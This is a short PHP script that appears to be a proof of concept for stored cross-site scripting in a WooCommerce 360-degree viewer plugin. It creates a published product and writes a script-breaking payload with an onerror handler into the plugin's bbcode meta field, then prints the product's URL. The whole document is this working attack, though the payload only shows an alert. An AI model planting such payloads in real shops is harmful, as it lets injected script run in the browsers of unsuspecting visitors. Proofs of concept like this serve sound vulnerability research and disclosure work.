<?php
// Create a simple WooCommerce product
$product = new WC_Product_Simple();
$product->set_name('XSS Test Product');
$product->set_regular_price('10.00');
$product->set_status('publish');
$product->set_image_id(856);
$product->set_gallery_image_ids(array(856));
$productId = $product->save();
echo "product_id=$productId\n";

// Now inject XSS payload into the 360-jsv bbcode field
$payload = '</script><img src=x onerror=alert(document.domain)>[360-jsv id=1]';
update_post_meta($productId, 'jsv_360_woo_bbcode_', $payload);
echo "payload_stored=true\n";
echo "product_url=" . get_permalink($productId) . "\n";
